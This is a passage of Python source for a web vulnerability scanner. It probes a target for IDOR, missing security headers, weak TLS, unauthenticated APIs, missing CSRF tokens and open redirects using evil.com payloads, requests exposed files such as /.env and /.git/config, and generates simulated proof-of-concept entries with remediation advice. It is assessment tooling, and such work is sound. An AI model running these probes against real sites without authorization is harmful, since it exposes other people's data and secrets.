        sensitive_keywords = ['email', 'username', 'password', 'phone', 'address',
                              'credit', 'account', 'firstname', 'lastname', 'dob']

        # Test common IDOR paths
        idor_paths = [
            '/userinfo.php?id={id}', '/user/{id}', '/profile/{id}',
            '/account/{id}', '/edit/{id}', '/api/user/{id}',
            '/api/order/{id}', '/document/{id}', '/order/{id}',
            '/download?file={id}', '/view?id={id}',
        ]
        for pattern in idor_paths:
            for test_id in ['1', '2', '0', '100']:
                url = f"{self.base_url}{pattern.replace('{id}', test_id)}"
                resp = self._req(url)
                if not resp or resp['status'] not in [200, 201]:
                    continue
                body = resp.get('body', '').lower()
                matched = [kw for kw in sensitive_keywords if kw in body]
                if matched:
                    findings.append({
                        'type': 'Insecure Direct Object Reference (IDOR)',
                        'url': url, 'parameter': 'id', 'payload': test_id,
                        'evidence': f'Sensitive data found without access control check: {matched[:4]}',
                        'severity': 'High', 'cvss': 7.5,
                        'remediation': (
                            'Enforce authorization checks on every resource access. '
                            'Use UUIDs instead of sequential IDs. '
                            'Verify ownership server-side before returning data.'
                        )
                    })
                    break

        # Test from crawled URL params
        id_params = ['id', 'user_id', 'uid', 'account_id', 'order_id', 'doc_id', 'file_id']
        for url, params in list(self._crawled_params.items())[:20]:
            for param in params:
                if param.lower() in id_params or param.lower().endswith('_id'):
                    for val in ['1', '2']:
                        test_url = self._inject_param(url, param, val)
                        resp = self._req(test_url)
                        if resp and resp['status'] == 200:
                            body = resp.get('body', '').lower()
                            if any(kw in body for kw in sensitive_keywords):
                                findings.append({
                                    'type': 'Potential IDOR via URL Parameter',
                                    'url': test_url, 'parameter': param, 'payload': val,
                                    'evidence': 'Sensitive data returned; verify authorization is enforced',
                                    'severity': 'High', 'cvss': 7.5,
                                    'remediation': 'Enforce server-side authorization for all resource IDs.'
                                })
                                break

        seen, deduped = set(), []
        for f in findings:
            k = f['url']
            if k not in seen:
                seen.add(k)
                deduped.append(f)
        return {'findings': deduped, 'patterns_tested': len(idor_paths)}

    # ── Security Headers ──────────────────────────────────────────────────────

    def check_headers(self):
        findings = []
        resp = self._req(self.base_url)
        if not resp:
            return {'findings': findings, 'headers_checked': 0}
        headers = {k.lower(): v for k, v in resp.get('headers', {}).items()}

        security_headers = {
            'x-frame-options': {
                'severity': 'Medium', 'cvss': 4.3,
                'desc': 'Missing X-Frame-Options — Clickjacking attack possible',
                'remediation': 'Add: X-Frame-Options: DENY or SAMEORIGIN'
            },
            'content-security-policy': {
                'severity': 'High', 'cvss': 6.1,
                'desc': 'Missing Content-Security-Policy — XSS attacks facilitated',
                'remediation': "Implement: Content-Security-Policy: default-src 'self'"
            },
            'x-content-type-options': {
                'severity': 'Medium', 'cvss': 3.7,
                'desc': 'Missing X-Content-Type-Options — MIME sniffing possible',
                'remediation': 'Add: X-Content-Type-Options: nosniff'
            },
            'strict-transport-security': {
                'severity': 'Medium', 'cvss': 5.9,
                'desc': 'Missing HSTS — SSL stripping / downgrade attacks possible',
                'remediation': 'Add: Strict-Transport-Security: max-age=31536000; includeSubDomains'
            },
            'x-xss-protection': {
                'severity': 'Low', 'cvss': 3.1,
                'desc': 'Missing X-XSS-Protection header',
                'remediation': 'Add: X-XSS-Protection: 1; mode=block'
            },
            'referrer-policy': {
                'severity': 'Low', 'cvss': 2.6,
                'desc': 'Missing Referrer-Policy — URL info may leak',
                'remediation': 'Add: Referrer-Policy: strict-origin-when-cross-origin'
            },
            'permissions-policy': {
                'severity': 'Low', 'cvss': 2.0,
                'desc': 'Missing Permissions-Policy — Browser features unrestricted',
                'remediation': 'Add: Permissions-Policy: camera=(), microphone=(), geolocation=()'
            },
        }

        for header, info in security_headers.items():
            if header not in headers:
                findings.append({
                    'type': 'Missing Security Header',
                    'header': header,
                    'description': info['desc'],
                    'severity': info['severity'],
                    'cvss': info['cvss'],
                    'remediation': info['remediation']
                })

        for h in ['server', 'x-powered-by', 'x-aspnet-version']:
            if h in headers and headers[h]:
                findings.append({
                    'type': 'Information Disclosure via Header',
                    'header': h,
                    'description': f'{h} reveals: {headers[h]}',
                    'severity': 'Low', 'cvss': 2.0,
                    'remediation': f'Remove or obscure the {h} header'
                })

        cookie_raw = headers.get('set-cookie', '')
        if cookie_raw:
            if 'httponly' not in cookie_raw.lower():
                findings.append({
                    'type': 'Insecure Cookie: Missing HttpOnly Flag',
                    'header': 'Set-Cookie',
                    'description': 'Session cookie accessible via JavaScript (XSS risk)',
                    'severity': 'Medium', 'cvss': 5.4,
                    'remediation': 'Add HttpOnly flag to all session cookies'
                })
            if 'secure' not in cookie_raw.lower():
                findings.append({
                    'type': 'Insecure Cookie: Missing Secure Flag',
                    'header': 'Set-Cookie',
                    'description': 'Cookie may be transmitted over HTTP',
                    'severity': 'Medium', 'cvss': 4.8,
                    'remediation': 'Add Secure flag to all sensitive cookies'
                })
            if 'samesite' not in cookie_raw.lower():
                findings.append({
                    'type': 'Insecure Cookie: Missing SameSite Attribute',
                    'header': 'Set-Cookie',
                    'description': 'SameSite not set — CSRF attacks facilitated',
                    'severity': 'Medium', 'cvss': 4.3,
                    'remediation': 'Add SameSite=Lax or SameSite=Strict to cookies'
                })

        return {'findings': findings, 'headers_checked': len(security_headers)}

    # ── SSL/TLS ───────────────────────────────────────────────────────────────

    def check_ssl(self):
        findings = []
        info = {'enabled': False, 'version': '', 'cipher': '',
                'cert_valid': False, 'cert_issuer': '', 'cert_expiry': '',
                'cert_subject': '', 'issues': []}
        try:
            ctx = ssl.create_default_context()
            with socket.create_connection((self.hostname, 443), timeout=8) as sock:
                with ctx.wrap_socket(sock, server_hostname=self.hostname) as ssock:
                    cert = ssock.getpeercert()
                    info.update({'enabled': True, 'version': ssock.version(),
                                 'cert_valid': True})
                    cipher = ssock.cipher()
                    info['cipher'] = cipher[0] if cipher else 'Unknown'
                    if cert:
                        subject = dict(x[0] for x in cert.get('subject', []))
                        issuer = dict(x[0] for x in cert.get('issuer', []))
                        info['cert_subject'] = subject.get('commonName', '')
                        info['cert_issuer'] = issuer.get('organizationName', '')
                        info['cert_expiry'] = cert.get('notAfter', '')

                    if info['version'] in ['SSLv2', 'SSLv3', 'TLSv1', 'TLSv1.1']:
                        findings.append({
                            'type': 'Weak TLS Version',
                            'description': f'Outdated TLS: {info["version"]}. Vulnerable to POODLE/BEAST.',
                            'severity': 'High', 'cvss': 7.4,
                            'remediation': 'Disable TLS 1.0/1.1. Use TLS 1.2+ only.'
                        })
        except ssl.SSLCertVerificationError as e:
            info['cert_valid'] = False
            findings.append({
                'type': 'Invalid/Self-Signed SSL Certificate',
                'description': f'Certificate validation failed: {str(e)[:100]}',
                'severity': 'High', 'cvss': 5.9,
                'remediation': 'Install a valid certificate from a trusted CA.'
            })
        except ConnectionRefusedError:
            findings.append({
                'type': 'HTTPS Not Available',
                'description': 'Port 443 refused — no HTTPS',
                'severity': 'High', 'cvss': 7.5,
                'remediation': 'Enable HTTPS with a valid SSL/TLS certificate.'
            })
        except Exception as e:
            info['issues'].append(str(e)[:100])

        return {'info': info, 'findings': findings}

    # ── API Discovery ─────────────────────────────────────────────────────────

    def discover_api_endpoints(self):
        found = []
        checked = []
        all_patterns = list(self.API_PATTERNS)
        api_like = [u for u in self._crawled_urls if any(kw in u for kw in ['/api/', '/v1/', '/v2/', '/rest/'])]
        all_patterns.extend(api_like[:10])

        for pattern in all_patterns:
            url = pattern if pattern.startswith('http') else f"{self.base_url}{pattern}"
            resp = self._req(url, timeout=6)
            checked.append(url)
            if not resp or resp['status'] in [0, 404]:
                continue
            body = resp.get('body', '')
            is_json = False
            try:
                json.loads(body)
                is_json = True
            except Exception:
                is_json = body.strip().startswith(('{', '['))

            entry = {'url': url, 'status': resp['status'],
                     'is_json': is_json, 'size': len(body), 'note': ''}
            if resp['status'] == 200 and is_json:
                entry['note'] = '⚠ Accessible without auth (JSON)'
                entry['severity'] = 'High'
            elif resp['status'] == 200:
                entry['note'] = 'Accessible without authentication'
            elif resp['status'] in [401, 403]:
                entry['note'] = f'Protected ({resp["status"]})'
            else:
                entry['note'] = f'Status: {resp["status"]}'
            found.append(entry)

        return {'found': found, 'checked': len(checked)}

    # ── CSRF ──────────────────────────────────────────────────────────────────

    def check_csrf(self):
        findings = []
        csrf_names = ['csrf', 'csrf_token', '_token', 'authenticity_token',
                      'csrfmiddlewaretoken', 'xsrf', '_csrf', 'anti_csrf', 'nonce']

        for form in self._crawled_forms:
            if form.get('method', 'GET').upper() != 'POST':
                continue
            inputs = form.get('inputs', [])
            has_csrf = any(
                any(ct in inp.get('name', '').lower() for ct in csrf_names)
                for inp in inputs
            )
            if not has_csrf:
                findings.append({
                    'type': 'Missing CSRF Token',
                    'url': form['action'],
                    'parameter': 'N/A',
                    'method': 'POST',
                    'payload': 'N/A',
                    'evidence': f'POST form at {form["action"]} has no CSRF token. '
                                f'Inputs: {[i["name"] for i in inputs if i.get("name")]}',
                    'severity': 'Medium', 'cvss': 5.4,
                    'remediation': (
                        'Add a unique, unpredictable CSRF token to all state-changing forms. '
                        'Validate the token server-side on every POST request.'
                    )
                })

        seen, deduped = set(), []
        for f in findings:
            if f['url'] not in seen:
                seen.add(f['url'])
                deduped.append(f)

        return {'findings': deduped, 'forms_checked': len(self._crawled_forms)}

    # ── Open Redirect ─────────────────────────────────────────────────────────

    def check_open_redirect(self):
        findings = []
        redirect_params = ['redirect', 'return', 'next', 'url', 'goto', 'dest',
                           'destination', 'redir', 'redirect_uri', 'return_url', 'continue', 'back']
        test_payloads = ['https://evil.com', '//evil.com', '/\\evil.com']

        for url, params in list(self._crawled_params.items())[:20]:
            for param in params:
                if any(rp in param.lower() for rp in redirect_params):
                    for payload in test_payloads[:2]:
                        resp = self._req(self._inject_param(url, param, payload))
                        if resp:
                            location = resp.get('headers', {}).get('Location', '')
                            if 'evil.com' in location:
                                findings.append({
                                    'type': 'Open Redirect',
                                    'url': url, 'parameter': param, 'payload': payload,
                                    'evidence': f'Redirected to: {location}',
                                    'severity': 'Medium', 'cvss': 4.7,
                                    'remediation': (
                                        'Validate redirect URLs against an allowlist. '
                                        'Never trust user-supplied redirect targets.'
                                    )
                                })
                                break

        return {'findings': findings}

    # ── OWASP Top 10 ─────────────────────────────────────────────────────────

    def check_owasp(self):
        findings = []

        # A01: Broken Access Control
        admin_paths = ['/admin', '/administrator', '/wp-admin', '/panel', '/cp', '/secured', '/manage']
        exposed_admin = []
        for path in admin_paths:
            r = self._req(f"{self.base_url}{path}", timeout=5)
            if r and r['status'] in [200, 302]:
                exposed_admin.append(path)
        findings.append({
            'category': 'A01:2021 — Broken Access Control',
            'checks': ['Admin panel exposure', 'IDOR', 'Directory traversal', 'Forced browsing'],
            'status': f'Potentially exposed admin paths: {exposed_admin}' if exposed_admin else 'No obvious access control bypass',
            'severity': 'High' if exposed_admin else 'Medium',
            'cvss': 7.5 if exposed_admin else 4.0
        })

        # A02: Cryptographic Failures
        is_https = self.base_url.startswith('https')
        findings.append({
            'category': 'A02:2021 — Cryptographic Failures',
            'checks': ['HTTPS enforcement', 'Cookie security', 'SSL/TLS version'],
            'status': 'HTTPS enforced' if is_https else '⚠ Site over HTTP — data unencrypted in transit',
            'severity': 'High' if not is_https else 'Low',
            'cvss': 7.5 if not is_https else 2.0
        })

        # A03: Injection
        findings.append({
            'category': 'A03:2021 — Injection (SQLi, XSS, LFI)',
            'checks': ['SQL Injection (error/boolean/time)', 'XSS (reflected/stored/DOM)', 'LFI/Path Traversal'],
            'status': 'Full injection suite executed — see Vulnerabilities tab',
            'severity': 'Critical', 'cvss': 9.8
        })

        # A04: Insecure Design
        findings.append({
            'category': 'A04:2021 — Insecure Design',
            'checks': ['Rate limiting', 'Input validation patterns', 'Security controls'],
            'status': 'Manual design review recommended',
            'severity': 'Medium', 'cvss': 5.3
        })

        # A05: Security Misconfiguration
        exposed_files = []
        for path in ['/phpinfo.php', '/.env', '/.git/config', '/server-status', '/debug.php', '/test.php']:
            r = self._req(f"{self.base_url}{path}", timeout=5)
            if r and r['status'] == 200:
                exposed_files.append(path)
        findings.append({
            'category': 'A05:2021 — Security Misconfiguration',
            'checks': ['Sensitive file exposure', 'Debug mode', 'Error verbosity', 'Default configs'],
            'status': f'Exposed: {exposed_files}' if exposed_files else 'No sensitive file exposure detected',
            'severity': 'High' if exposed_files else 'Medium',
            'cvss': 7.5 if exposed_files else 4.0
        })

        # A06: Vulnerable Components
        tech = self.detect_technologies()
        comps = []
        if tech.get('server') and tech['server'] != 'Unknown':
            comps.append(f"Server: {tech['server']}")
        if tech.get('powered_by'):
            comps.append(f"Platform: {tech['powered_by']}")
        findings.append({
            'category': 'A06:2021 — Vulnerable & Outdated Components',
            'checks': ['Version fingerprinting', 'Component disclosure'],
            'status': f'Identified: {", ".join(comps)}' if comps else 'Components not disclosed',
            'severity': 'Medium', 'cvss': 5.5
        })

        # A07: Auth Failures
        auth_issues = []
        for path in ['/login', '/login.php', '/signin']:
            r = self._req(f"{self.base_url}{path}", timeout=5)
            if r and r['status'] == 200:
                body = r.get('body', '').lower()
                if 'captcha' not in body and 'recaptcha' not in body:
                    auth_issues.append(f'No CAPTCHA on {path}')
                if 'too many' not in body and 'locked' not in body:
                    auth_issues.append(f'No brute-force lockout on {path}')
                break
        findings.append({
            'category': 'A07:2021 — Identification & Authentication Failures',
            'checks': ['Brute force protection', 'CAPTCHA', 'Account lockout', 'Default credentials'],
            'status': '; '.join(auth_issues) if auth_issues else 'Auth endpoints checked',
            'severity': 'High' if auth_issues else 'Low',
            'cvss': 7.5 if auth_issues else 2.0
        })

        # A08: Integrity Failures (SRI)
        resp = self._req(self.base_url)
        sri_missing_count = 0
        if resp:
            body = resp.get('body', '')
            ext_scripts = re.findall(
                r'<script[^>]+src=["\']https?://(?!' + re.escape(self.hostname) + r')[^"\']+["\']',
                body, re.IGNORECASE
            )
            sri_missing_count = sum(1 for s in ext_scripts if 'integrity=' not in s)
        findings.append({
            'category': 'A08:2021 — Software & Data Integrity Failures',
            'checks': ['Subresource Integrity (SRI)', 'External script validation'],
            'status': f'{sri_missing_count} external scripts missing SRI' if sri_missing_count else 'SRI check passed',
            'severity': 'Medium' if sri_missing_count else 'Low',
            'cvss': 4.8 if sri_missing_count else 1.0
        })

        # A09: Logging Failures
        verbose = False
        for p in ["/?id='", '/nonexistent-xyz-12345']:
            r = self._req(f"{self.base_url}{p}", timeout=5)
            if r and r['status'] in [200, 500]:
                body = r.get('body', '').lower()
                if any(kw in body for kw in ['stack trace', 'traceback', 'exception in', 'debug info', 'mysqli_']):
                    verbose = True
                    break
        findings.append({
            'category': 'A09:2021 — Security Logging & Monitoring Failures',
            'checks': ['Verbose errors', 'Stack trace exposure', 'Log files'],
            'status': '⚠ Verbose error messages exposed' if verbose else 'No verbose errors detected',
            'severity': 'Medium' if verbose else 'Low',
            'cvss': 5.3 if verbose else 2.0
        })

        # A10: SSRF
        ssrf_params = []
        for url, params in list(self._crawled_params.items())[:15]:
            for p in params:
                if any(kw in p.lower() for kw in ['url', 'uri', 'host', 'callback',
                                                    'webhook', 'fetch', 'proxy', 'dest', 'redirect']):
                    ssrf_params.append(f'{p} at {url}')
        findings.append({
            'category': 'A10:2021 — Server-Side Request Forgery (SSRF)',
            'checks': ['URL parameters', 'Redirect params', 'Webhook endpoints'],
            'status': f'Potential SSRF params: {ssrf_params[:3]}' if ssrf_params else 'No obvious SSRF parameters',
            'severity': 'High' if ssrf_params else 'Medium',
            'cvss': 7.2 if ssrf_params else 3.5
        })

        return {'findings': findings}

    # ── Phase 4: Analysis ─────────────────────────────────────────────────────

    def analyze_vulnerabilities(self, all_results):
        all_vulns = []
        severity_order = {'Critical': 0, 'High': 1, 'Medium': 2, 'Low': 3, 'Info': 4}

        def collect(key):
            src = all_results.get(key, {})
            for f in (src.get('findings', []) if isinstance(src, dict) else []):
                if f.get('severity', 'Info') not in ['Info', '']:
                    all_vulns.append(f)

        for k in ['xss', 'sqli', 'lfi', 'idor', 'headers', 'ssl', 'csrf', 'open_redirect']:
            collect(k)

        seen, deduped = set(), []
        for v in all_vulns:
            k = f"{v.get('url','')}::{v.get('parameter','')}::{v.get('type','')}"
            if k not in seen:
                seen.add(k)
                deduped.append(v)

        deduped.sort(key=lambda x: severity_order.get(x.get('severity', 'Info'), 5))

        counts = {'Critical': 0, 'High': 0, 'Medium': 0, 'Low': 0, 'Info': 0}
        for v in deduped:
            counts[v.get('severity', 'Info')] = counts.get(v.get('severity', 'Info'), 0) + 1

        score = counts['Critical'] * 10 + counts['High'] * 7 + counts['Medium'] * 4 + counts['Low'] * 1
        risk = 'Critical' if score > 30 else 'High' if score > 15 else 'Medium' if score > 5 else 'Low'

        poc_examples = []
        type_seen = set()
        for v in deduped:
            vt = v.get('type', '')
            if vt in type_seen:
                continue
            type_seen.add(vt)
            if 'XSS' in vt:
                poc_examples.append({
                    'vuln': vt,
                    'poc': f"Inject into [{v.get('parameter','?')}] at {v.get('url','')}: {v.get('payload','')}",
                    'impact': 'Session hijacking, credential theft, defacement, malware distribution',
                    'note': 'Simulated PoC — authorized lab use only'
                })
            elif 'SQL Injection' in vt:
                poc_examples.append({
                    'vuln': vt,
                    'poc': f"Inject [{v.get('parameter','?')}] at {v.get('url','')}: {v.get('payload','')}",
                    'impact': 'Full database dump, auth bypass, RCE via INTO OUTFILE',
                    'note': 'Simulated PoC — authorized lab use only'
                })
            elif 'LFI' in vt or 'Path Traversal' in vt:
                poc_examples.append({
                    'vuln': vt,
                    'poc': f"{v.get('url','')} [{v.get('parameter','file')}]={v.get('payload','')}",
                    'impact': 'System file disclosure, config exposure, potential RCE via log poisoning',
                    'note': 'Simulated PoC — authorized lab use only'
                })
            elif 'IDOR' in vt:
                poc_examples.append({
                    'vuln': vt,
                    'poc': f"Enumerate IDs: {v.get('url','')}",
                    'impact': 'Unauthorized access to other users\' data, privacy violation',
                    'note': 'Simulated PoC — authorized lab use only'
                })

        return {
            'vulnerabilities': deduped,
            'severity_counts': counts,
            'risk_score': score,
            'overall_risk': risk,
            'poc_examples': poc_examples,
            'remediation_priority': deduped[:8]
        }
